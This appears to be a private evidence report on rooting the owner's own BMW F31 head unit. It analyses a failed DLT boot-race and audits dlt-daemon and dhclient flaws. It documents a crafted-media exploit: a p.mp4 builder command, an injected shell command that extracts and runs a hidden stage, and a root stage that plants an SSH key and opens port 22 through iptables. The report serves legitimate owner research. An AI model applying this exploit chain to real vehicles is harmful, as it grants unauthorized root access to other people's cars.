# 26 Car DLT Boot-Race Final Analysis, Service Audits and FLIC Handoff (2026-12-28)

Private evidence report for the owner F31 EntryNav 1 (HU_ENTRYNAV, SW
130.026.001, CAFD 00000DED_003_015_041, VIN data in raw captures). This report
supersedes the forward-looking parts of the earlier 26-car DLT reports where
they still assumed a live boot-race client could win by connecting at the
LayerManager marker.

## 1. Scope and constraints

- Vehicle: F31 EntryNav 1, 130.026.001, owner car ("26 car"). Parked, ignition
  on, charger connected during all live work described here.
- Coding: TRACE/HUTR = `0x01` (`ext_tracing`, hybrid field profile); NCD
  signature valid; CPS committed. The original `0x00` backup remains in the
  private workspace and is archived in this repository.
- Network: laptop ENET/USB-Ethernet interface `en11`, `203.0.113.93/16`;
  HU `eth0` `203.0.113.10/16`, MAC `XX:XX:XX:XX:XX:XX`; persistent DHCP
  helper answering only the HU MAC. OBD2/ENET gateway `203.0.113.108`.
- No 08-car stick, image, installer or address was used on the 26 car. No
  public comment, issue, PR or other outward-facing action was performed.
- The private root credential (verified in `docs/ROOT-CREDENTIAL-2026-12-26.md`)
  is not duplicated in this report. The FLIC payload contains only a dedicated
  RSA public key; its private key stays at
  `~/.f31-carplay-installer/ssh/id_rsa`, outside the repository.
- No claim of hardware root/SSH is made here. At the time of writing (20:03 CET)
  TCP 22 remained closed and no FLIC root-stage marker had been seen.

## 2. Executive summary

1. **The DLT boot-race is structurally impossible through eth0 on this
   hardware.** LayerManager starts extremely early: its startup marker is near
   kernel uptime 5.65 s. The internal USB Ethernet device (smsc95xx) does not
   appear until kernel uptime 11.78 s, links up at 14.89 s and completes DHCP at
   about 18.5 s. There is no TCP 3490 client path during the LayerManager and
   HMI startup window.
2. **The marker and HMI commit seen by the boot-race client were already in
   dlt-daemon's client ringbuffer.** In the 19:33 fast run the 0x1001 service
   OK response was at stream offset 4,529,026 while the marker/HMI commit were
   at 214,188/284,257. The daemon sends the connection notice first and then
   blocks in the synchronous ringbuffer flush (up to 10 MB) without reading
   client control messages. A large ringbuffer before the OK response proves
   the marker and HMI commit happened before the client connected.
3. **Earlier 1.3-5 s warmup-ACK measurements were not intrinsic callback
   latency.** A raw single-socket DLT client measured a 0x1001 ACK in **4.665
   ms** on the running HMI while draining 10.4 MB of logs. The old DltSession
   path performed per-frame Python parsing/hex storage and the boot captures
   had a large pre-connect ringbuffer flush.
4. **No in-place LayerManager restart is available.** LayerManager.service has
   no `Restart=`. Its `OnFailure=msr-fake-action@%n.service` runs
   `/usr/bin/msr-lobby.sh`, whose failure path suspends the watchdog and drives
   a system reset (`StopHeartBeat` / "System is going to be reset"), not a
   LayerManager-only restart. Crashing LayerManager therefore cannot preserve
   the network for a second attempt.
5. Other remote avenues examined and closed: the `dlt-system` 0x1001 shell
   callback is a hardened logging stub; DLT daemon 2.9.0 known overflow issues
   have no reachable >10 KB block source; the daemon `FD_SET` overflow is
   blocked by the 1024 soft `RLIMIT_NOFILE`; the old ISC dhclient 4.2.1-P1
   CVE-2018-5732 overflow is unreachable behind the 4095-byte client receive
   buffer and DHCP scripts do not pass attacker-controlled text into `eval`.
6. **Active route: FLIC USB media chain.** A car26-specific W1 FLIC payload
   `p.mp4` (23,140 bytes, SHA-256
   `2d7c221007e3352bb609f14ab41758de7cf2fe722889305e6dd849de861654b8`) was built
   and passed the vmostAuxInUSB static verifier. Its root stage installs a
   dedicated key and runs `debug_mode_manager start` (plus direct sshd and
   explicit eth0 iptables fallbacks). The debug firewall profile explicitly
   accepts TCP/22 on eth0 through `debug-input-hsfz`. The user attempted the
   USB playback at 20:00-20:03 CET; the exact HMI message is not yet captured
   and SSH 22 was still closed at 20:03 CET.

## 3. Target state at the start of this span

- Previous context: hybrid TRACE=0x01 boot had exposed TCP 3490 on hu eth0;
  SSH 22 remained closed. Two earlier boot-race attempts (17:59 and 18:15) and
  one warmup-only run (18:35) failed to reach a leak.
- The 18:54 SYS/CMD probe was still unarchived at the start of this span.
- Known root credential verified offline; intended escalation after any local
  `logging`/`uidsdiag` shell is `debug_mode_manager start` + SSH, or a local
  LPE (PwnKit/DirtyCow/PSM) if the helper is unavailable.
- DLT 3490 was the only live remote service in hybrid mode. All other scanned
  listeners (3804/3806, 13 DSI high ports, UDP 3804) were RST/silent, and SSH
  22 was closed.

## 4. Tools and method changes in this span

- `tools/car26_dlt_context_probe.py`: configurable 0x1001 injection probe for a
  chosen APID/CTID, with keyword-filtered DLT observation.
- `tools/car26_dlt_latency_probe.py`: one TCP connection, raw `recv()` loop
  with no per-frame parsing, ringbuffer drain, one benign 0x1001 warmup and
  ACK timing.
- `tools/car26_dlt_fast_race_probe.py`: fast boot-race client with:
  - OBD reset then monitor-socket close detection;
  - a tight connect loop (2 ms retry, 0.2 s timeout) that keeps the first
    successful socket;
  - one TCP connection used for both receive and control;
  - a rolling byte-window scanner for startup/HMI/ACK events (no JSON/hex work
    in the hot path);
  - exact stream offsets and monotonic receive timestamps;
  - raw stream saved to gzip evidence.
- `tools/car26_flic_watch.py`: background TCP/22 poller plus raw DLT watcher
  for `FLIC_CAR26` kernel markers during the USB attempt.
- All copies are archived under `scripts/car26-2026-12-28/` with SHA-256
  coverage in `references/car26-2026-12-28-evidence/SHA256SUMS.txt`.

## 5. Live DLT 0x1001 latency on the running HMI (XX:XX:XX:XX:XX:XX CET)

Command (workspace root):

```
python3 tools/car26_dlt_latency_probe.py --host 203.0.113.10 \
  --token 54321 --timeout 10 --drain-quiet 0.8 --drain-max 25 \
  --post-ack-grace 0.3
```

Results:

| Measurement | Value |
| --- | --- |
| Connection | 19:24:29 CET, one TCP socket, `connect_ms` 0.987 |
| Initial drain | 10,369,038 bytes in 25.007 s; stream never went quiet |
| Warmup send | 19:24:54 CET, 42-byte 0x1001 frame, token 54321 |
| ACK | 4.665 ms after send |
| ACK position | 1,268 bytes into the post-send stream |
| Handler log | `Got a diagnostic trap with length 16 Data Content :0 0 0 0 0 54321` |
| Post-test ports | 3490 OPEN, 22 closed |
| Leak/overflow | None sent |

The single-socket client worked for injections; both log delivery and control
ACK are carried on one socket. The raw scanner processed the 5.94 MB boot
capture offline in 0.004 s, so Python CPU/scanning was not the limiting factor
in the earlier large delays.

Significance: once LayerManager is running, the 0x1001 handler and its DLT
round-trip are fast (~5 ms). The boot-race failure is not caused by a slow
0x1001 handler. The old warmup ACK timings were dominated by client-side
per-frame processing and, on a cold boot, by the daemon ringbuffer flush.

## 6. Fast boot-race run (XX:XX:XX:XX:XX:XX CET)

Command:

```
python3 tools/car26_dlt_fast_race_probe.py --reset --token 67890 \
  --trigger-timeout 60 --post-trigger-duration 10 --post-ack-grace 1.0 \
  --ack-timeout 5 --chunk-size 4096
```

### 6.1 Run sequence

| Event | Time / value |
| --- | --- |
| Probe start | 19:32:33 CET |
| OBD reset (`11 01`) | 19:32:34 CET, response `5101` |
| Old DLT port closed | 19:32:37 CET (2.64 s after reset) |
| Connect loop | 144 attempts over 29.313 s; all early attempts timed out, indicating no reachable HU network |
| New DLT connection | 19:33:06 CET |
| First data | +497.475 ms after connect (`connection_notice`) |
| `XServer initialisation completed` | stream offset 212,390 at +826.622 ms |
| `Initialization complete success` (trigger) | stream offset 214,188 at +826.622 ms |
| Warmup sent | stream offset 214,883 at +827.303 ms (0.682 ms after trigger) |
| `Startup complete. EnterMainloop` | stream offset 215,483 at +827.591 ms |
| HMI connect (`Connect from application HmiMain3D`) | stream offset 272,783 at +854.644 ms |
| HMI commit (`CommitCommand() from HmiMain3D`) | stream offset 284,257 at +863.534 ms |
| Daemon 0x1001 service response OK | stream offset 4,529,026 |
| Warmup ACK in the raw stream | stream offset 5,317,272 at +4,060.699 ms |
| Raw stream size | 5,938,457 bytes; 54,553 DLT frames |

The client sent the warmup 36 ms before the HMI commit **in stream order**, yet
the daemon did not acknowledge the 0x1001 service request until 4.5 MB later,
and the handler's ACK appeared after 5.3 MB. This is the signature of the client
reading a ringbuffer flush rather than live events.

### 6.2 Proof that the marker and HMI commit were in the ringbuffer

1. `dlt-daemon` sends `dlt_daemon_control_send_connection_info` first. In the
   vendor binary `dlt_daemon_process_client_connect` (0xf908), the call at
   0xfa20 occurs before the `client_connections == 1` test at 0xfa24 and the
   call to `dlt_daemon_send_ringbuffer_to_client` at 0xfa54.
2. `dlt_daemon_send_ringbuffer_to_client` (0xf67c) is a synchronous loop:
   `while ((length = dlt_buffer_pull(...)) > 0)` followed by `send()` to each
   client. It does not return to the main select loop, and therefore does not
   read client control messages, until the stored blocks are drained.
3. The client ringbuffer limit is 10,000,000 bytes
   (`DLT_DAEMON_RINGBUFFER_MAX_SIZE`), with a 500,000-byte minimum and 500,000
   step. The full 5.94 MB received in this run fits inside it.
4. When the daemon finally processed the request it emitted the 0x1001 service
   response (APID `DA1`, CTID `DC1`, msin 0x26, payload `01 10 00 00 00`, i.e.
   service ID 0x1001 and status OK) at offset 4,529,026. The ACK was only at
   5,317,272. Everything before the OK response was still the pre-connect
   ringbuffer flush.
5. The stream starts with `Connection: new client on fd:61` and then the auto
   `get_log_info` responses and bootwart logs generated before the client
   connected; the startup marker and HMI commit appear inside that historical
   sequence.

Therefore the line "warmup sent 36 ms before HMI commit" is an artifact of the
buffer order and the client's receive timestamps. In wall-clock time the HMI
commit had already happened long before the client sent the warmup; the OK
response was blocked behind a multi-megabyte ringbuffer flush.

### 6.3 Kernel uptime evidence in the same stream

The raw stream also carries `/proc/kmsg` messages captured by `dlt-system`, with
kernel timestamps:

| Stream offset | Kernel uptime | Message |
| --- | --- | --- |
| 215,930 | 5.649454 s | `systemd[1]: Initializing watchdog for LayerManager.service @ 10000000 usec` (near the marker at 214,188) |
| 4,428,482 | 25.216176 s | `eth0: no IPv6 routers present` (just before the daemon OK response at 4,529,026) |
| 4,529,026 | after 25.2 s | 0x1001 service OK response |

The kernel boot logs in the same capture show the interface timeline:

| Kernel uptime | Event |
| --- | --- |
| 11.776778 s | `usb 2-1: New USB device found, idVendor=0424, idProduct=9e08` |
| 12.447214 s | `smsc95xx v1.0.4` loaded |
| 12.515851 s | `smsc95xx 2-1:1.0: eth1: register 'smsc95xx' ... XX:XX:XX:XX:XX:XX` |
| 12.807635 s | udev renames `eth1` to `eth0`; `dhclient-udev-script.sh start` runs |
| 13.376689 s | `ADDRCONF(NETDEV_UP): eth0: link is not ready` |
| 14.891759 s | `smsc9500: VOH mode enabled` |
| 14.893789 s | `ADDRCONF(NETDEV_CHANGE): eth0: link becomes ready` |
| 14.894888 s | `eth0: link up, 100Mbps, full-duplex` |
| 18.457891 s | `entering dhclient-exit-hooks, dumping variables` |
| 25.216176 s | `eth0: no IPv6 routers present` |

DHCP client syslog in the same stream shows `DHCPDISCOVER on eth0` at system
time 18:32:59 UTC (19:32:59 CET) and `DHCPOFFER from 203.0.113.93`. LayerManager
therefore starts at about 5.65 s, roughly 6 s before the Ethernet device even
exists and about 13 s before a usable DHCP/DLT client path.

Note on clock conversion: the unit's syslog timestamps are UTC while the laptop
logs are CET (UTC+1); the DHCP event at 18:32:59 UTC corresponds to 19:32:59
CET, consistent with the OBD reset at 19:32:34 CET and connect at 19:33:06 CET.

### 6.4 Consequence

The DLT boot-race needs a client connected before the LayerManager marker and
before the HMI commit (measured at +44 ms/+54 ms after the marker in the passive
18:24 capture). On this hardware the first usable network path appears at
~11.8 s, several seconds after the LayerManager/HMI window has closed. The DLT
route cannot satisfy its precondition via eth0.

## 7. No LayerManager restart path with the network kept up

- `lib/systemd/system/LayerManager.service` has no `Restart=` directive and no
  `RestartSec=`.
- It has `OnFailure=msr-fake-action@%n.service`. That unit runs
  `/usr/bin/msr-lobby.sh %i` as root.
- `msr-lobby.sh` suspends systemd watchdog monitoring, sends SIGTRAP to the
  failed service's tasks and enters its reset path ("System is going to be
  reset", `StopHeartBeat.service`), designed to reset the head unit rather than
  restart only LayerManager.
- `HMI.service` has `Requires=LayerManager.service` and `After=LayerManager.service`;
  it also has no `Restart=`.
- No service, DLT callback, udev/DBus script or other inspected path restarts
  LayerManager alone. A headunit reboot restores the same boot order and drops
  the network, so crashing LayerManager does not create a usable second window.

This closes the "restart LayerManager while the client stays connected" idea
unless a new runtime control path is found later.

## 8. Other remote avenues closed in this span

### 8.1 dlt-system 0x1001 shell callback is a stub

Live probe at 18:54:21 CET using `tools/car26_dlt_context_probe.py`:

- Target APID/CTID: `SYS` / `CMD`.
- Service ID: `0x1001`.
- Data: `echo DLT_SHELL_PROBE\0` (the data sent was ASCII plus NUL).
- Live DLT output at +1.599 s, twice:

```
SYS/MGR msin=0x31: dlt-system-shell, injection called but function is disabled. Cmd=<prefix>echo DLT_SHELL_PROBE
```

- Capture: 94,696 frames in 4 s; saved as
  `references/car26-2026-12-28-evidence/dlt-context-probe-20261228-185421.jsonl.gz`.
- `dlt-system` imports no `system`, `popen`, `exec*` or `spawn`; the callback
  only logs the command text. The route is closed.

### 8.2 DLT daemon 2.9.0 audit

- Binary: `extract/evfs_root/1608752697/ev_fs/usr/bin/dlt-daemon`; version
  strings 2.9.0 Feb 2019; vendor-patched (functions not in upstream v2.9.0).
- **CVE-2020-36244 / ringbuffer overflow**: client ringbuffer min 500,000
  bytes, step/growth 500,000, max 10,000,000. A remote client cannot directly
  place a large user message into it; libdlt caps one user log buffer at 2048
  bytes, DLT file-transfer chunks are 1024 bytes, and daemon responses to
  client requests are small. No reachable >500 KB message source was found.
  Not proven impossible in every local scenario, but no remote primitive was
  identified.
- **Upstream issue #829** is present in the binary: `dlt_daemon_send_ringbuffer_to_client`
  (0xf67c) pulls ringbuffer blocks into a static 10,024-byte `.bss` buffer at
  0x23fdc; `dlt_buffer_get` (0x18f18) logs "Size check 3 failed" for a block
  larger than max_size but still copies the full block. No source of a single
  >10,024-byte block was found: user messages are capped at 2048, file data at
  1024, and auto `get_log_info` responses are per-app/context and small. The
  bound is a bug, but it is not reachable by the available remote inputs.
- Other control handlers inspected (`set_log_level`, `get_log_info`,
  `callsw_cinjection`) show out-of-bounds reads on short payloads but no
  attacker-selected write primitive. `callsw_cinjection` routes only to
  registered callbacks; the complete consumer map is LayerManager
  (0x1000..0x1004), dlt-system 0x1001 (stub) and screenapp 0x2001 (screenshot,
  runs as logging). No other DLT callback consumer was found in the rootfs.
- Known newer logstorage/UDP/DLTv2 control bugs (issues #824, #879, #900,
  #902, #903, etc.) target code that is not present in this 2.9.0-based binary.

### 8.3 FD_SET / RLIMIT_NOFILE

- `dlt_daemon_process_client_connect` calls `FD_SET(in_sock, &master)` without
  checking `FD_SETSIZE`; a descriptor >= 1024 would overflow the `fd_set`.
- `dlt.service` has no `LimitNOFILE=`, and `systemd 44` only applies limits
  that are configured (`execute.c` skips NULL entries). No manager default
  override was found in `/etc/systemd/system.conf`.
- The kernel 3.1.10 init default is `RLIMIT_NOFILE = {INR_OPEN_CUR=1024,
  INR_OPEN_MAX=4096}`; PID1 inherits it and passes it to units. HARD is 4096
  but soft is 1024, and file-descriptor allocation is bounded by the soft limit.
- Live DLT logs report new client fds 61 and 75 during boot; the daemon has
  many open FIFO/control descriptors. It can therefore never allocate fd 1024
  in this environment and the `FD_SET` overflow is not reachable.
- Caveat: this rests on PID1 not having raised its soft limit before systemd.
  No such code or configuration was found in the firmware.

### 8.4 ISC dhclient 4.2.1-P1 and DHCP options

The HU `/opt/system/sbin/dhclient` is ISC DHCP 4.2.1-P1 (SHA-256
`1982c48a95648ea6a88babc3abb28bb942f41301e0e91d683554ea1e19c336e4`), started
as root by udev. `/etc/dhclient-script` (in AFS `conn/etc/dhclient-script`) has
`eval "ifconfig ..."` lines, and DHCPv4 options are concatenated
(`dhcp_universe.concat_duplicates = 1`).

- **CVE-2018-5732** affects dhclient 4.2.1-P1: `pretty_print_option` uses a
  static 32,768-byte `optbuf` and expands `X/x` options without a final bounds
  check. The bug is real, but the client's receive buffer in
  `common/discover.c got_one()` is only 4,095 bytes. After the 236-byte fixed
  DHCP header at most ~3,859 bytes of options can be parsed. Option 61 format
  `X` expands by at most ~3x (hex + colon) to ~11.6 KB, and text escaping by at
  most ~4x to ~15.4 KB, both below 32,768 bytes. The client is not started with
  `-6`; DHCPv6, where option lengths are 16-bit, is not in use. No IPv4 trigger
  of the 32 KB overflow was found.
- **CVE-2011-0997** hostname command injection is fixed in this binary: the
  "suspect value in %s option - discarded" sanitizer and `check_option_values`
  are present. Hostname values are restricted to alphanumeric, `-`, `_`, `.`;
  there is no whitespace or shell metacharacter that could split the unquoted
  `hostname $new_host_name` call.
- The `eval` lines receive only numeric/IP fields generated by the client
  (`new_broadcast_address`, `new_subnet_mask`, `new_interface_mtu`, etc.), not
  free-form attacker text. `medium` and `metric_arg` come from client/interface
  state, not server options. The script is therefore not a command injection
  path.
- Other inspected client bugs are DoS-only (e.g. CVE-2015-8605) and do not
  provide code execution.

### 8.5 Consumer and service map

- Confirmed injection consumers: LayerManagerService + libTegra2Renderer
  (root, 0x1000..0x1004; 0x1001 OOB), dlt-system (root, 0x1001 stub),
  screenapp (logging, 0x2001 screenshot under `/var/screenshot/`).
- libLayerManagerCommands and libLayerManagerGraphicGLESv2 export the helper
  but no additional live callback was identified.
- No other binary in the rootfs references the injection registration API.
- The EQ_tool services (3804/3806) were not listening and their known handlers
  use constant commands; no upload/write path was found. The 13 DSI high ports
  had no listener.

## 9. FLIC USB work for the 26 car

### 9.1 Why FLIC is now the active route

The DLT boot-race is unavailable via eth0 and no in-place LayerManager restart
exists. The FLIC media chain is the remaining path with a qemu-proven root
stage. It needs only a normal FAT32 USB stick and one media playback by the
owner; it does not require the DUB-E100/AX88772B USB Ethernet adapter because
the custom root stage opens SSH over the existing eth0/OBD2-ENET link.

### 9.2 Payload and static verification

Builder command (from the repository root):

```
python3 exploit/flic_stock/build_usb_payload.py \
  --out $WORKSPACE/re/car26-flic/p.mp4 \
  --exploit w1-cmd \
  --root-stage exploit/flic_stock/root_stage_car26.sh \
  --pubkey-file "$HOME/.f31-carplay-installer/ssh/id_rsa.pub" \
  --filename p.mp4
```

Recorded output:

```
wrote .../re/car26-flic/p.mp4 (23140 bytes) exploit=w1-cmd
  command (120 chars): f=$(find "/media" -name "p.mp4"|head -1);[ -n "$f" ]&&dd if="$f" of=/tmp/b bs=1 skip=007132 2>/dev/null;sh /tmp/b "$f";#
  pubkey=.../.f31-carplay-installer/ssh/id_rsa.pub (380 chars)
  boot_off=7132 root_off=8966 bootstrap=1834 root_stage=14174
  trailer=last FLX frame (frame size extended, not appended)
```

- Payload: `references/car26-2026-12-28-evidence/flic-car26-p.mp4` and the
  delivery copy `re/car26-flic/p.mp4` (outside the repo).
- Size: **23,140 bytes** (> 4,096-byte media blocksize).
- SHA-256: `2d7c221007e3352bb609f14ab41758de7cf2fe722889305e6dd849de861654b8`.
- Embedded key: RSA 2048, comment `f31-car26-flic`, fingerprint
  `SHA256:/q969i/KciQZPWgzJ5qpJEtVKLmX3+ZRADkiAYpFdB4`. Only the public key is
  embedded; the private key is at `~/.f31-carplay-installer/ssh/id_rsa`.
- W1 fixed-mode verifier command and result:

```
python3 exploit/flic_stock/tests/verify_vmost_payload.py \
  --elf extract/afs_root/1410191851/app_fs/media/bin/vmostAuxInUSB \
  --writes /tmp/car26_writes.json --mode fixed --expect-cmd "$CMD"
```

```
PASS g_uri_unescape_string@got 0x1973ac re-armed to PLT0 0xb3728
PASS fake strtab 0x198950 contains __libc_system
PASS fake symbol table 0x198940 index 0 is valid global FUNC symbol
PASS fake versym 0x198968 index 0 is zero
PASS reloc for PLT index 101 at 0x198960 is R_ARM_JUMP_SLOT -> g_uri_unescape_string@got
PASS --expect-cmd is required for this mode
PASS command stored at 0x197020 (121 bytes)
PASS command ends before DT_HASH entry 0x19715c
PASS _ZNKSs5c_strEv@got 0x1978b8 -> gadget 0xb4d84
PASS payload contains payload writes
VERIFY OK mode=fixed arm=g_uri_unescape_string n=101
```

Full transcript: `references/car26-2026-12-28-evidence/flic-car26-build-verify.txt`.
The verification is static against the real `vmostAuxInUSB` ELF. The actual
`vmostAuxInUSB` runtime, real media listing/playback and real psmd/sshd are
**not** hardware-verified.

### 9.3 Custom root stage (`exploit/flic_stock/root_stage_car26.sh`)

Adapted from the stock HUTR=0 root stage with these car26 changes:

1. Logs every stage line to `/tmp/flic_stock_root.log` and mirrors it to
   `/dev/kmsg` as `FLIC_CAR26 ...` when not running under test overrides. This
   makes the root-stage progress visible in the unauthenticated DLT `/proc/kmsg`
   stream.
2. Installs the embedded public key in `/home/root/.ssh/authorized_keys`
   (`/root` is a symlink to `/home/root` in the EVFS) with strict permissions.
3. Prepares `/var/empty/sshd`, `/run/sshd` and host-key modes, then runs
   `debug_mode_manager start`. The vendor helper:
   - enables/starts the sshd systemd service;
   - loads ASIX/Edimax modules;
   - activates the debug firewall (`fw-debug-mode-v4`), whose
     `debug-input-hsfz` chain accepts TCP/22 (and 3490) on `eth0`;
   - writes the persistent debug switch `/var/opt/firewall/switch`.
4. If debug_mode_manager did not leave sshd running, starts
   `/usr/sbin/sshd` directly as a fallback.
5. Adds explicit fallback iptables rules for the existing OBD2/ENET link:
   - INPUT from `203.0.113.1/16` to TCP 22;
   - INPUT from `203.0.113.93/32` to TCP 22;
   - OUTPUT to `203.0.113.1/16` with TCP source port 22;
   - plus the original usbDLink0 rules for `192.0.2.1/24`.
6. Keeps the stock ASIX/Edimax module and usbDLink0 bring-up helper, so the
   stage still works if a supported adapter is later attached.

Relevant debug-firewall evidence from
`extract/afs_root/1410191851/app_fs/system/etc/fw/fw-debug-mode-v4`:

```
-A INPUT -i eth0 -j debug-input-hsfz
-A debug-input-hsfz -p tcp -m tcp --dport 22 -j ACCEPT
-A debug-input-hsfz -p tcp -m tcp --dport 3490 -j ACCEPT
-A OUTPUT -m state --state RELATED,ESTABLISHED -j ACCEPT
```

Root home check: `extract/evfs_root/1608752697/ev_fs/etc/passwd` lists
`root:x:0:0:root:/root:/bin/sh` and the EVFS contains `root -> /home/root`.
`sshd_config` has `PasswordAuthentication yes`, `UsePAM yes` and leaves
`PermitRootLogin` at its OpenSSH 5.2p1 default. Both the embedded key and the
already-verified root credential are therefore usable once SSH starts.

### 9.4 Owner playback procedure and current status

Procedure given to the owner:

1. Copy `p.mp4` to the root directory of a FAT32 USB stick; keep it the only
   media file on the stick.
2. Insert the stick into the head unit USB data port (center console/armrest,
   not a charge-only port).
3. In the head unit: MEDIA -> USB -> Directory/Folder or Music (not Videos) ->
   select the entry shown as `p` (the extension is hidden in the browser).
4. Keep the stick inserted and the unit powered for at least 60 seconds. The
   W1 chain fires on the second `playTrack`; if playback stops, play `p` again.
5. Keep the OBD2/ENET link and DHCP helper running so SSH 22 can be reached at
   `203.0.113.10` as soon as the root stage completes.

Status at 20:03 CET:

- The user reported that the head unit displayed a message about the media
  contents; the exact wording (whether "can be played" or "cannot be played")
  and whether a playback progress bar appeared are not yet captured.
- `car26_flic_watch.py` had seen no `FLIC_CAR26` marker in the DLT kernel log.
- TCP 22 was still closed (`TimeoutError`); DLT 3490 was open; the DHCP helper
  was running with a 7200 s duration.
- No root/SSH claim is made for this FLIC attempt.

## 10. Current network and car state (20:03 CET)

| Item | State |
| --- | --- |
| HU eth0 | `203.0.113.10` via persistent DHCP helper, MAC `XX:XX:XX:XX:XX:XX` |
| TCP 3490 | OPEN |
| TCP 22 | closed (`TimeoutError`) |
| DHCP helper | running (7200 s, started 20:00 CET) |
| FLIC markers | none observed |
| Root/SSH | not obtained in this span |
| Car | parked, ignition on, charger connected; no additional reset since 19:32-19:33 test |
| Display | no new crash observed; user interaction/playback attempted at 20:00-20:03; exact HMI message pending |

## 11. Evidence and scripts inventory

New files archived in this commit (SHA-256 in
`references/car26-2026-12-28-evidence/SHA256SUMS.txt`):

- `references/car26-2026-12-28-evidence/dlt-fast-race-20261228-193233.raw.gz`
  and `.summary.json`: full 5.94 MB raw stream and event summary from the fast
  boot-race test.
- `references/car26-2026-12-28-evidence/dlt-latency-20261228-192429.raw.gz`
  and `.summary.json`: running-HMI 4.665 ms latency probe.
- `references/car26-2026-12-28-evidence/dlt-context-probe-20261228-185421.jsonl.gz`:
  full 0x1001 SYS/CMD probe capture (contains vehicle telemetry; private).
- `references/car26-2026-12-28-evidence/dlt-shell-probe-20261228-185421.log`:
  console log with the "function is disabled" response.
- `references/car26-2026-12-28-evidence/flic-car26-p.mp4` and
  `flic-car26-build-verify.txt`: FLIC payload and build/verifier transcript.
- `references/car26-2026-12-28-evidence/enet-dhcp12.log`, `enet-dhcp13.log`:
  DHCP helper logs around the boot-race test and FLIC attempt.
- `scripts/car26-2026-12-28/car26_dlt_context_probe.py`,
  `car26_dlt_latency_probe.py`, `car26_dlt_fast_race_probe.py`,
  `car26_flic_watch.py`: exact archived scripts.
- `scripts/car26-2026-12-28/build_car26_flic.sh`: rebuild helper for the
  car26 FLIC payload (requires the local private key's `.pub` file).
- `scripts/car26-2026-12-28/car26_ssh_login.sh`: legacy-compatible SSH login
  helper (ssh-rsa, group14-sha1), private key stays external.
- `exploit/flic_stock/root_stage_car26.sh`: custom car26 root stage.

Earlier artifacts remain unchanged in the same evidence directory (coding
snapshots, boot captures, warmup capture, DHCP logs).

## 12. Reproduction notes

- Running the fast boot-race test again would only reproduce the ringbuffer
  observation; the daemon cannot read the warmup before the flush ends and the
  HMI window has already closed. Do not send a leak payload or repeat
  marker-time warmup/leak sequences on this boot path.
- The FLIC route is the next live test. A replay should be accompanied by a
  detailed DLT media capture (HMI/media/vmostAuxInUSB messages) and by checking
  `/dev/kmsg` for `FLIC_CAR26` markers, then polling TCP 22. If the head unit
  refuses to play the file, record the exact message and the directory/mode
  used; that determines whether the container/extension or the media-browser
  path needs to be adapted.
- If SSH opens, use `scripts/car26-2026-12-28/car26_ssh_login.sh` (or the
  password fallback via expect) and capture `id`, `uname -a`, process list and
  the root-stage log; do not expose the root credential in public output.

## 13. Knowledge database updates

- Added findings F-055 through F-061 covering the SYS/CMD stub, DLT daemon
  audit, FD_SET/RLIMIT, DHCP client audit, live latency, boot-order block, and
  FLIC preparation.
- Added sources S42-S49 for the final report, raw evidence, new scripts, FLIC
  payload/verification, debug firewall profile, dlt-daemon binary, dhclient
  binaries/config and the SYS/CMD shell-probe evidence.
- Marked Q-018 answered; added Q-019/Q-020 for the FLIC hardware trigger and
  fallback routes.
- Added N-016 through N-019 for the FLIC playback diagnosis, retirement of the
  DLT boot-race, fallback options and post-root actions.

## 14. Open questions

- Q-019: Does the FLIC payload actually fire in the real media player? Does
  `vmostAuxInUSB` reach the second `playTrack`, does `psmd CreateNewUser` give
  root, and does `debug_mode_manager start` open SSH 22 on eth0? The user's
  observed HMI message and the media playback state need to be captured.
- Q-020: If the W1 media trigger fails, is the feasible fallback a modified
  media/container trigger, a runtime heap exploit of the running-HMI 0x1001 OOB,
  or a hardware/USB-Ethernet path?

## 15. Non-claims and caveats

- The FLIC payload's static verification is not a hardware result; W1 runtime,
  media listing, EOS/second-play trigger, PSM D-Bus root path, real sshd and
  debug firewall have not yet been confirmed on the 26 car.
- The DLT daemon reachability arguments for issue #829 and CVE-2020-36244 are
  based on static review of the 2.9.0 binary and its inputs; they are not a
  proof that no memory-corruption bug exists anywhere in the daemon.
- The FD_SET conclusion assumes the systemd-managed dlt-daemon inherits the
  kernel default soft RLIMIT_NOFILE=1024; this matches the unit and systemd
  sources examined, and observed fds 61/75.
- Raw captures contain VIN and vehicle telemetry. Keep this report and evidence
  in the private repository; do not paste raw logs into public channels.
